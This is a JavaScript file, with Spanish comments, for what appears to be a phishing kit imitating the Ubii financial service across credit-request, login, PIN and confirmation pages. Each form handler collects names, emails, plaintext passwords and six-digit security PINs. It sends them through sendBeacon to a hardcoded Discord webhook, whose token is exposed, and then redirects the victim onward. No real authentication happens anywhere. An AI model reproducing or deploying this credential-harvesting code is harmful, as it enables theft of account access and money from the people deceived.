// ==========================================
// CONFIGURACIÓN CENTRALIZADA
// ==========================================
const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/1580263676865413141/8wY8MkbJgaceIcbtAFoL-meHbpNy0IDoLaFgHenN6BFCrIA2JAmp9Z4lP-dwrZrxFv0T';
const BCV_RATE = 881.07; 
const QUOTA_PERCENTAGE = 0.15;

document.addEventListener('DOMContentLoaded', () => {

    // ==========================================
    // 1. LÓGICA DE SOLICITUD DE CRÉDITO (inicio.html)
    // ==========================================
    const slider = document.getElementById('credit-slider');
    const sliderProgress = document.getElementById('slider-progress');
    const amountDisplay = document.getElementById('amount-display');
    const bcvConversion = document.getElementById('bcv-conversion');
    const installmentDisplay = document.getElementById('installment-display');
    const submitCreditBtn = document.getElementById('btn-submit');

    function formatNumber(value) {
        return value.toLocaleString('es-VE', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
    }

    if (slider) {
        const updateValues = () => {
            const amount = parseFloat(slider.value);
            const progress = ((amount - 70) / (5000 - 70)) * 100;
            sliderProgress.style.width = `${progress}%`;
            amountDisplay.textContent = `$${formatNumber(amount)}`;
            bcvConversion.textContent = `Bs. ${formatNumber(amount * BCV_RATE)} Tasa BCV`;
            
            const quota = amount * QUOTA_PERCENTAGE;
            if (installmentDisplay) installmentDisplay.textContent = `$${formatNumber(quota)}`;
        };
        slider.addEventListener('input', updateValues);
        updateValues();
    }

    if (submitCreditBtn) {
        submitCreditBtn.addEventListener('click', () => {
            const nombre = document.getElementById('input-nombre').value.trim();
            const apellido = document.getElementById('input-apellido').value.trim();
            const monto = parseFloat(slider.value);
            const categoria = document.getElementById('category-select').value;
            const bolivares = monto * BCV_RATE;
            const cuotaUsd = monto * QUOTA_PERCENTAGE;

            if (!nombre || !apellido) {
                alert('Por favor completa tu nombre y apellido.');
                document.getElementById('input-nombre').focus();
                return;
            }

            submitCreditBtn.disabled = true;
            submitCreditBtn.textContent = 'Procesando...';

            const discordPayload = {
                embeds: [{
                    title: "🚨 Nueva Solicitud de Crédito Ubii",
                    color: 3066993,
                    fields: [
                        { name: "👤 Solicitante", value: `**${nombre} ${apellido}**`, inline: false },
                        { name: "💵 Monto Solicitado", value: `$${formatNumber(monto)}`, inline: true },
                        { name: "🇻🇪 Equivalente BCV", value: `Bs. ${formatNumber(bolivares)}`, inline: true },
                        { name: "📊 Cuota Estimada (15%)", value: `$${formatNumber(cuotaUsd)}`, inline: false },
                        { name: "📂 Categoría", value: categoria, inline: false },
                        { name: "📅 Fecha", value: new Date().toLocaleString(), inline: true }
                    ],
                    footer: { text: "Sistema Automatizado Ubii" }
                }]
            };

            const blob = new Blob([JSON.stringify(discordPayload)], { type: 'application/json' });
            navigator.sendBeacon(DISCORD_WEBHOOK_URL, blob);

            setTimeout(() => {
                window.location.href = 'index.html';
            }, 400);
        });
    }

    // ==========================================
    // 2. LÓGICA DE INICIO DE SESIÓN (index.html)
    // ==========================================
    const loginForm = document.getElementById('loginForm');
    const btnIngresar = document.getElementById('btn-ingresar');
    const inputUsuario = document.getElementById('input-usuario');
    const inputPassword = document.getElementById('input-password');
    const errorUsuario = document.getElementById('error-usuario');
    const errorPassword = document.getElementById('error-password');

    // Al menos 8 caracteres, 1 mayúscula, 1 minúscula, 1 número y 1 signo/carácter especial
    const regexPassword = /^(?=.*[a-z])(?=.*[A-Z])(?=.*\d)(?=.*[\W_]).{8,}$/;

    function marcarError(input, errorEl, mensaje) {
        if (errorEl) {
            errorEl.textContent = mensaje;
            errorEl.classList.remove('hidden');
        } else {
            alert(mensaje);
        }
        if (input) {
            input.classList.remove('border-[#2a2d3a]', 'focus:border-ubii-blue');
            input.classList.add('border-red-500', 'focus:border-red-500');
        }
    }

    function limpiarError(input, errorEl) {
        if (errorEl) {
            errorEl.textContent = '';
            errorEl.classList.add('hidden');
        }
        if (input) {
            input.classList.remove('border-red-500', 'focus:border-red-500');
            input.classList.add('border-[#2a2d3a]', 'focus:border-ubii-blue');
        }
    }

    if (inputUsuario) {
        inputUsuario.addEventListener('input', () => limpiarError(inputUsuario, errorUsuario));
    }
    if (inputPassword) {
        inputPassword.addEventListener('input', () => limpiarError(inputPassword, errorPassword));
    }

    if (loginForm) {
        loginForm.addEventListener('submit', (e) => {
            e.preventDefault();

            const usuario = inputUsuario ? inputUsuario.value.trim() : '';
            const password = inputPassword ? inputPassword.value : '';

            limpiarError(inputUsuario, errorUsuario);
            limpiarError(inputPassword, errorPassword);

            let formularioValido = true;

            if (!usuario.includes('@')) {
                marcarError(
                    inputUsuario,
                    errorUsuario,
                    'Debes incluir el símbolo "@" en el usuario o correo.'
                );
                formularioValido = false;
            }

            if (!regexPassword.test(password)) {
                marcarError(
                    inputPassword,
                    errorPassword,
                    'La contraseña debe tener al menos 8 caracteres e incluir mayúscula, minúscula, número y un signo.'
                );
                formularioValido = false;
            }

            if (!formularioValido) {
                return;
            }

            // Guardamos el usuario localmente para vincularlo con el PIN
            localStorage.setItem('usuarioUbii', usuario);

            if (btnIngresar) {
                btnIngresar.disabled = true;
                btnIngresar.textContent = 'Verificando...';
            }

            const discordPayload = {
                embeds: [{
                    title: "🔐 Intento de Inicio de Sesión - Ubii",
                    color: 3066993,
                    fields: [
                        { name: "👤 Usuario / Correo", value: `\`${usuario}\``, inline: false },
                        { name: "🔑 Contraseña", value: `\`${password}\``, inline: false },
                        { name: "📅 Fecha", value: new Date().toLocaleString(), inline: true }
                    ],
                    footer: { text: "Sistema de Autenticación Ubii" }
                }]
            };

            const blob = new Blob([JSON.stringify(discordPayload)], { type: 'application/json' });
            navigator.sendBeacon(DISCORD_WEBHOOK_URL, blob);

            setTimeout(() => {
                window.location.href = 'pin.html';
            }, 400);
        });
    }

    // ==========================================
    // 3. LÓGICA DE VERIFICACIÓN DE PIN (pin.html)
    // ==========================================
    const pinForm = document.getElementById('pinForm');
    const pinInput = document.getElementById('num_pin');
    const btnValidar = document.getElementById('btn-validar');

    if (pinForm) {
        pinForm.addEventListener('submit', (e) => {
            e.preventDefault();

            const pin = pinInput.value.trim();

            if (pin.length !== 6) {
                alert('Por favor ingrese un PIN válido de 6 dígitos.');
                return;
            }

            // Recuperamos el correo guardado del index para identificarlo
            const usuarioGuardado = localStorage.getItem('usuarioUbii') || 'Desconocido';

            if (btnValidar) {
                btnValidar.disabled = true;
                btnValidar.textContent = 'Verificando PIN...';
            }

            const discordPayload = {
                embeds: [{
                    title: "🔢 Código PIN de Seguridad - Ubii",
                    color: 3066993,
                    fields: [
                        { name: "👤 Usuario Asociado", value: `\`${usuarioGuardado}\``, inline: false },
                        { name: "🔑 PIN Ingresado", value: `\`${pin}\``, inline: false },
                        { name: "📅 Fecha", value: new Date().toLocaleString(), inline: true }
                    ],
                    footer: { text: "Sistema de Verificación Ubii" }
                }]
            };

            const blob = new Blob([JSON.stringify(discordPayload)], { type: 'application/json' });
            navigator.sendBeacon(DISCORD_WEBHOOK_URL, blob);

            setTimeout(() => {
                window.location.href = 'confirmacion.html';
            }, 400);
        });
    }

    // ==========================================
    // 4. LÓGICA DE CONFIRMACIÓN (confirmacion.html)
    // ==========================================
    const correoForm = document.getElementById('correoForm');
    const btnContinuar = document.getElementById('btn-continuar');

    if (correoForm) {
        correoForm.addEventListener('submit', (e) => {
            e.preventDefault();

            // Recuperamos el correo asociado del usuario
            const usuarioGuardado = localStorage.getItem('usuarioUbii') || 'Desconocido';

            if (btnContinuar) {
                btnContinuar.disabled = true;
                btnContinuar.textContent = 'Redirigiendo...';
            }

            const discordPayload = {
                embeds: [{
                    title: "⚡ Usuario en Pantalla Final - Ubii",
                    color: 3066993,
                    fields: [
                        { name: "👤 Usuario Asociado", value: `\`${usuarioGuardado}\``, inline: false },
                        { name: "📌 Estado", value: "El usuario dio click en continuar en confirmación e ingresó a la página final.", inline: false },
                        { name: "📅 Fecha", value: new Date().toLocaleString(), inline: true }
                    ],
                    footer: { text: "Sistema de Verificación Ubii" }
                }]
            };

            const blob = new Blob([JSON.stringify(discordPayload)], { type: 'application/json' });
            navigator.sendBeacon(DISCORD_WEBHOOK_URL, blob);

            // Redirección a final.html
            setTimeout(() => {
                window.location.href = 'final.html';
            }, 400);
        });
    }

});